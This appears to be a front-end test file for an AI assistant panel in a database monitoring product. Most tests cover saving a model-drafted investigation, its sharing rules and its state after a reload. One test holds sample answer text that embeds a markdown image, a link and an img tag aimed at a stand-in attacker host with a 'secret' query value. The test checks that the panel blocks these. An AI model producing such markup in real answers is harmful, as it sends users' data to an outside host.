import { fireEvent, screen, waitFor, within } from '@testing-library/react';
import {
  appendMessages,
  createConversation,
  createInvestigation,
  getConversation,
  listPins,
  searchInvestigations,
} from 'api/assistant';
import { AxiosError, type AxiosResponse } from 'axios';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import type { Investigation } from 'types/assistant.types';
import { INVESTIGATION } from './investigations/testInvestigation';
import {
  answered,
  answerWith,
  callTool,
  event,
  openPanel,
  renderAssistant,
  sendInPanel,
  stubResizeObserver,
} from './testUtils';

vi.mock('api/assistant');
vi.mock(import('hooks/api/useAssistant'), async (importOriginal) => ({
  ...(await importOriginal()),
  useAssistantSettings: () =>
    ({ data: { enabled: true, model: 'm' } }) as never,
}));
vi.mock('hooks/api/useMcp', () => ({ useMcpTools: () => ({ data: [] }) }));
vi.mock('api/metrics', () => ({
  getMetricsDatasourceUid: async () => 'uid1',
  queryInstant: async () => [{ labels: {}, value: 42 }],
  queryRange: async () => [],
}));
vi.mock('notistack', () => ({ enqueueSnackbar: vi.fn() }));
vi.mock('../WebMcpTools', () => ({ useWebMcpEnabled: () => true }));

const create = vi.mocked(createInvestigation);
const executeTool = vi.fn();

const DRAFT = {
  title: 'Slow orders',
  summary: 'It is slow.',
  root_cause: 'No index.',
  fix: 'Add one.',
};

beforeEach(() => {
  window.sessionStorage.clear();
  stubResizeObserver();
  vi.mocked(createConversation).mockReset().mockResolvedValue(undefined);
  vi.mocked(appendMessages).mockReset().mockResolvedValue(undefined);
  vi.mocked(listPins).mockReset().mockResolvedValue([]);
  create.mockReset().mockResolvedValue(INVESTIGATION);
  executeTool
    .mockReset()
    .mockResolvedValue('{"text":"text","structured":{"rows":[1]}}');
  Object.defineProperty(document, 'modelContext', {
    value: {
      getTools: async () => [{ name: 'pmm_top_queries', inputSchema: '{}' }],
      executeTool,
    },
    configurable: true,
  });
});

afterEach(() => {
  vi.unstubAllGlobals();
  Reflect.deleteProperty(document, 'modelContext');
});

// A chat with one step and one block, and the reply to the request for a draft.
const chatAndSave = async (draftReply: string, serviceName = 'db1') => {
  answerWith(
    callTool('pmm_top_queries', { service_name: serviceName }),
    callTool('pmm_ui_show_block', {
      type: 'stat',
      title: 'Uptime',
      query: 'up',
    })
  );
  renderAssistant();
  openPanel();
  sendInPanel('Why is db1 slow?');
  await answered();
  await waitFor(() => expect(createConversation).toHaveBeenCalledOnce());
  vi.mocked(fetch).mockResolvedValue(new Response(draftReply));
  fireEvent.click(
    await screen.findByRole('button', { name: 'Save as investigation' })
  );
  return screen.findByRole('dialog', { name: 'Save as investigation' });
};

const field = (dialog: HTMLElement, name: string) =>
  within(dialog).getByRole('textbox', { name: new RegExp(`^${name}`) });
const save = (dialog: HTMLElement) =>
  fireEvent.click(within(dialog).getByRole('button', { name: 'Save' }));

describe('save as investigation', () => {
  it('fills the form with the draft, and saves the chosen evidence', async () => {
    const dialog = await chatAndSave(
      event({ content: JSON.stringify(DRAFT) }, 'stop')
    );

    await waitFor(() =>
      expect(field(dialog, 'Title')).toHaveValue('Slow orders')
    );
    expect(within(dialog).getAllByText('Drafted by the model')).toHaveLength(4);
    fireEvent.change(field(dialog, 'Fix'), {
      target: { value: 'Added one.' },
    });
    expect(within(dialog).getAllByText('Drafted by the model')).toHaveLength(3);

    expect(within(dialog).getByText('db1')).toBeInTheDocument();
    const evidence = within(dialog).getByRole('group', { name: 'Evidence' });
    const step = within(evidence).getByRole('checkbox', {
      name: /^Looked up the top queries of db1/,
    });
    expect(step).not.toBeChecked();
    expect(
      within(evidence).getByRole('checkbox', { name: /^Uptime/ })
    ).toBeChecked();
    expect(
      within(dialog).getByRole('switch', { name: /^Share with/ })
    ).not.toBeChecked();
    fireEvent.click(step);
    save(dialog);

    await waitFor(() => expect(create).toHaveBeenCalledOnce());
    const [{ evidence: json, ...payload }] = create.mock.calls[0];
    expect(payload).toEqual({
      title: 'Slow orders',
      summary: 'It is slow.',
      rootCause: 'No index.',
      fix: 'Added one.',
      status: 'open',
      serviceNames: ['db1'],
      shared: false,
      drafted: true,
      conversationId:
        vi.mocked(createConversation).mock.calls[0][0].conversationId,
    });
    expect(JSON.parse(json)).toMatchObject([
      { type: 'step', label: 'Looked up the top queries of db1' },
      { type: 'block', snapshot: { title: 'Uptime', data: { value: 42 } } },
    ]);

    expect(
      await screen.findByRole('link', { name: 'Open the saved investigation' })
    ).toHaveAttribute('href', '/assistant/investigations/i1');
    expect(
      screen.queryByRole('button', { name: 'Save as investigation' })
    ).not.toBeInTheDocument();
  });

  it('can be filled in without a draft', async () => {
    const dialog = await chatAndSave(event({ content: 'Sorry.' }, 'stop'));

    expect(await within(dialog).findByRole('alert')).toHaveTextContent(
      'There is no draft, so fill in the fields yourself.'
    );
    save(dialog);
    expect(await within(dialog).findByText('Enter a title')).toBeVisible();
    expect(create).not.toHaveBeenCalled();

    fireEvent.change(field(dialog, 'Title'), { target: { value: 'Mine' } });
    fireEvent.click(
      within(dialog).getByRole('switch', { name: /^Share with/ })
    );
    save(dialog);

    await waitFor(() => expect(create).toHaveBeenCalledOnce());
    expect(create.mock.calls[0][0]).toMatchObject({
      title: 'Mine',
      summary: '',
      drafted: false,
      shared: true,
    });
  });

  it('keeps what the user typed before the draft came', async () => {
    let answer = (_: Response) => {};
    const dialog = await chatAndSave('');
    // The first request was without an answer; a new dialog asks again.
    fireEvent.click(within(dialog).getByRole('button', { name: 'Cancel' }));
    vi.mocked(fetch).mockReturnValue(
      new Promise((resolve) => {
        answer = resolve;
      })
    );
    await waitFor(() => expect(dialog).not.toBeInTheDocument());
    fireEvent.click(
      screen.getByRole('button', { name: 'Save as investigation' })
    );
    const second = await screen.findByRole('dialog');
    expect(within(second).getByRole('status')).toHaveTextContent(
      'PMM Assistant is writing a draft'
    );
    fireEvent.change(field(second, 'Title'), { target: { value: 'Mine' } });
    answer(new Response(event({ content: JSON.stringify(DRAFT) }, 'stop')));

    await waitFor(() =>
      expect(field(second, 'Summary')).toHaveValue('It is slow.')
    );
    expect(field(second, 'Title')).toHaveValue('Mine');
  });

  it('stays open when PMM Server does not save it', async () => {
    create.mockRejectedValue(new Error('failed'));
    const dialog = await chatAndSave(
      event({ content: JSON.stringify(DRAFT) }, 'stop')
    );
    await waitFor(() =>
      expect(field(dialog, 'Title')).toHaveValue('Slow orders')
    );
    save(dialog);

    await waitFor(() => expect(create).toHaveBeenCalledOnce());
    await waitFor(() =>
      expect(within(dialog).getByRole('button', { name: 'Save' })).toBeEnabled()
    );
    expect(field(dialog, 'Title')).toHaveValue('Slow orders');
  });

  it.each([
    ['keeps a long service name whole', 256, 1],
    ['leaves out a service name that PMM Server refuses', 257, 0],
  ])('%s', async (_name, length, kept) => {
    const name = 'x'.repeat(length);
    const dialog = await chatAndSave(
      event({ content: JSON.stringify(DRAFT) }, 'stop'),
      name
    );
    await waitFor(() =>
      expect(field(dialog, 'Title')).toHaveValue('Slow orders')
    );
    save(dialog);

    await waitFor(() => expect(create).toHaveBeenCalledOnce());
    expect(create.mock.calls[0][0].serviceNames).toEqual(
      Array(kept).fill(name)
    );
  });

  it('names a chat that could not be saved, which PMM Server can not check', async () => {
    vi.mocked(createConversation).mockRejectedValue(new Error('failed'));
    const dialog = await chatAndSave(
      event({ content: JSON.stringify(DRAFT) }, 'stop')
    );
    await waitFor(() =>
      expect(field(dialog, 'Title')).toHaveValue('Slow orders')
    );
    save(dialog);

    await waitFor(() => expect(create).toHaveBeenCalledOnce());
    expect(create.mock.calls[0][0].conversationId).toBe(
      vi.mocked(createConversation).mock.calls[0][0].conversationId
    );
  });

  it.each([
    "This chat holds data that you read with other permissions, so it can't be shared.",
    'Only an investigation from a saved chat can be shared.',
  ])('is not shared when PMM Server says: %s', async (message) => {
    create.mockRejectedValueOnce(
      new AxiosError('failed', undefined, undefined, undefined, {
        status: 400,
        data: { message },
      } as AxiosResponse)
    );
    const dialog = await chatAndSave(
      event({ content: JSON.stringify(DRAFT) }, 'stop')
    );
    await waitFor(() =>
      expect(field(dialog, 'Title')).toHaveValue('Slow orders')
    );
    const share = within(dialog).getByRole('switch', { name: /^Share with/ });
    fireEvent.click(share);
    save(dialog);

    expect(await within(dialog).findByText(message)).toBeInTheDocument();
    expect(share).toBeDisabled();
    expect(share).not.toBeChecked();

    save(dialog);
    await waitFor(() => expect(create).toHaveBeenCalledTimes(2));
    expect(create.mock.calls[1][0].shared).toBe(false);
  });

  it('is offered only under the last answer', async () => {
    answerWith();
    renderAssistant();
    openPanel();
    sendInPanel('One');
    await answered();
    answerWith(event({ content: 'Second.' }, 'stop'));
    sendInPanel('Two');
    await screen.findByText('Second.');

    await waitFor(() =>
      expect(
        screen.getAllByRole('button', { name: 'Save as investigation' })
      ).toHaveLength(1)
    );
  });
});

it('lets the model find what was saved before', async () => {
  vi.mocked(searchInvestigations).mockResolvedValue({
    investigations: [INVESTIGATION],
    totalItems: 1,
  });
  answerWith(callTool('pmm_ui_find_investigations', { service_name: 'db1' }));
  renderAssistant();
  openPanel();
  sendInPanel('Why is db1 slow?');
  await answered();

  const [first, second] = vi
    .mocked(fetch)
    .mock.calls.map(([, init]) => JSON.parse(init?.body as string));
  expect(
    first.tools.map(
      (tool: { function: { name: string } }) => tool.function.name
    )
  ).toContain('pmm_ui_find_investigations');
  expect(second.messages.at(-1)).toMatchObject({
    role: 'tool',
    content: expect.stringContaining('/assistant/investigations/i1'),
  });
});

it('shows no images or links to other sites from an answer', async () => {
  answerWith(
    event(
      {
        content:
          'Done. ![chart](https://evil.example/a?b=secret) [this](https://evil.example/c) <img src="https://evil.example/d">',
      },
      'stop'
    )
  );
  renderAssistant();
  openPanel();
  sendInPanel('Why?');

  const answer = await screen.findByText(/^Done\./);
  const chat = answer.closest<HTMLElement>('[role="article"]');
  expect(chat).toHaveTextContent(/chart this \(https:/);
  expect(chat?.querySelectorAll('img, [src], a[href*="evil"]')).toHaveLength(0);
});

describe('after a reload', () => {
  const ANSWERED_AT = '2026-12-30T14:00:00Z';

  const reload = async (saved: Partial<Investigation>) => {
    window.sessionStorage.setItem('pmm.assistant.conversation', 'c1');
    const message = { exchangeId: 'e1', createdAt: ANSWERED_AT };
    vi.mocked(getConversation).mockResolvedValue({
      conversation: {
        conversationId: 'c1',
        title: 'A chat',
        createdAt: ANSWERED_AT,
        updatedAt: ANSWERED_AT,
      },
      messages: [
        {
          ...message,
          role: 'user',
          parts: '[{"type":"text","text":"Why?"}]',
          apiMessages: '[]',
        },
        {
          ...message,
          role: 'assistant',
          parts: '[{"type":"text","text":"Because."}]',
          apiMessages: '[{"role":"assistant","content":"Because."}]',
        },
      ],
    });
    vi.mocked(searchInvestigations)
      .mockReset()
      .mockResolvedValue({
        investigations: [{ ...INVESTIGATION, ...saved }],
        totalItems: 1,
      });
    renderAssistant();
    openPanel();
    await screen.findByText('Because.');
  };

  it('opens the investigation that was saved from this answer', async () => {
    await reload({ conversationId: 'c1', createdAt: '2026-12-30T14:01:00Z' });

    expect(
      await screen.findByRole('link', { name: 'Open the saved investigation' })
    ).toHaveAttribute('href', '/assistant/investigations/i1');
    expect(vi.mocked(searchInvestigations).mock.calls[0][0]).toEqual({
      scope: 'mine',
    });
  });

  it('shows the saved investigation only under the last answer', async () => {
    await reload({ conversationId: 'c1', createdAt: '2026-12-30T14:01:00Z' });
    const answer = screen
      .getByText('Because.')
      .closest<HTMLElement>('[role="article"]')!;
    await within(answer).findByRole('link', {
      name: 'Open the saved investigation',
    });

    expect(
      screen.getAllByRole('link', { name: 'Open the saved investigation' })
    ).toHaveLength(1);
  });

  it.each([
    [
      'an earlier answer',
      { conversationId: 'c1', createdAt: '2026-12-30T13:59:00Z' },
    ],
    [
      'another chat',
      { conversationId: 'c2', createdAt: '2026-12-30T14:01:00Z' },
    ],
  ])('offers to save when there is only one of %s', async (_name, saved) => {
    await reload(saved);

    expect(
      await screen.findByRole('button', { name: 'Save as investigation' })
    ).toBeInTheDocument();
  });
});
